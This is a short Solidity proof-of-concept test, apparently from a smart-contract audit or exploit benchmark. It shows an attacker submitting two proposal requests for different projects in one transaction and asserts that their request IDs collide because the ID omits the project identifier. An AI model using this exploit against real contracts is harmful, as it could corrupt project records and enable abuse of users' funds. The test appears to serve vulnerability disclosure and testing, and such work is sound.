// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.26;

import "./ExhibitHarness.sol";

contract Exploit_185_L00_r2 is ExhibitHarness {
    function exploit() internal override {
        _impact("token_decimals", 18);

        address attacker = address(0xA77AC4);
        string memory param = "eyJ0eXBlIjoiREEifQ==";
        string memory url = "https://app.crestal.network";
        bytes32 p1 = keccak256("project-one");
        bytes32 p2 = keccak256("project-two");

        // Attacker submits two proposal requests for two distinct projects in the
        // SAME transaction (hence identical block.timestamp).
        vm.startPrank(attacker);
        bytes32 rid1 = blueprint.createProjectIDAndProposalRequest(p1, param, url);
        bytes32 rid2 = blueprint.createProjectIDAndProposalRequest(p2, param, url);
        vm.stopPrank();

        // requestID omits projectId -> both projects collide on the same requestID
        assertEq(rid1, rid2, "proposal requestIDs did not collide");

        (, bytes32 stored1,) = blueprint.getProjectInfo(p1);
        (, bytes32 stored2,) = blueprint.getProjectInfo(p2);
        assertEq(stored1, rid1, "p1 requestProposalID mismatch");
        assertEq(stored2, rid2, "p2 requestProposalID mismatch");
        assertEq(stored1, stored2, "projects do not share colliding requestID");
    }
}
